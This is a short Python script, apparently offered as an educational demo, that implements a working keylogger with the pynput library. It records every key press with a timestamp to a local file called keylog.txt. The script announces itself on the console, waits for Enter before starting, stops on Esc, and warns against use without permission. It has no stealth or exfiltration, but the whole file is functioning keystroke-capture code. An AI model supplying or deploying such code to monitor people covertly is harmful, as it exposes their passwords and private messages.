from pynput import keyboard
import datetime
import os

# Define the log file name
LOG_FILE = "keylog.txt"

def on_press(key):
    """
    This function is called when a key is pressed.
    It logs the key press to the LOG_FILE.
    """
    try:
        # Get the current timestamp
        timestamp = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')

        # Handle special keys (e.g., Space, Enter, Shift)
        if hasattr(key, 'name'):
            # Convert special key names to a more readable format
            key_name = f"[{key.name.upper()}]"
            if key.name == 'space':
                log_entry = " " # Log a space instead of [SPACE]
            elif key.name == 'enter':
                log_entry = "\n" # Log a newline for Enter
            elif key.name == 'backspace':
                log_entry = "[BACKSPACE]" # Indicate backspace
            else:
                log_entry = key_name
        else:
            # Handle alphanumeric keys
            log_entry = key.char

        # Log the timestamp and the key
        with open(LOG_FILE, "a") as f:
            f.write(f"{timestamp}: {log_entry}\n")
        
        # Optional: Print to console for debugging/demonstration
        print(f"Logged: {timestamp}: {log_entry}")

    except AttributeError:
        # For non-character keys (e.g., Ctrl, Alt, Shift - when not named explicitly)
        # pynput handles many of these, but this is a fallback.
        # print(f"Special key {key} pressed") # Can uncomment for debugging
        pass # Do nothing for other special keys if not interested

def on_release(key):
    """
    This function is called when a key is released.
    It's used here to stop the listener if the 'esc' key is pressed.
    """
    # If the Escape key is released, stop the listener
    if key == keyboard.Key.esc:
        print("\nEscape key pressed. Stopping keylogger.")
        return False # This stops the listener

def start_keylogger():
    """
    Starts the keylogger, listening for keyboard events.
    """
    print(f"Keylogger started. All keystrokes will be logged to {LOG_FILE}")
    print("Press 'Esc' to stop the keylogger.")

    # Create the log file if it doesn't exist (or clear it if desired, here we append)
    if not os.path.exists(LOG_FILE):
        with open(LOG_FILE, "w") as f:
            f.write("Keylogger started at: " + datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S') + "\n")

    # Set up the listener
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join() # Join the listener thread to the main thread

if __name__ == "__main__":
    print("WARNING: This is a basic keylogger for educational purposes only.")
    print("DO NOT use this on systems you do not own or have explicit permission to monitor.")
    input("Press Enter to start the keylogger or Ctrl+C to quit: ")
    start_keylogger()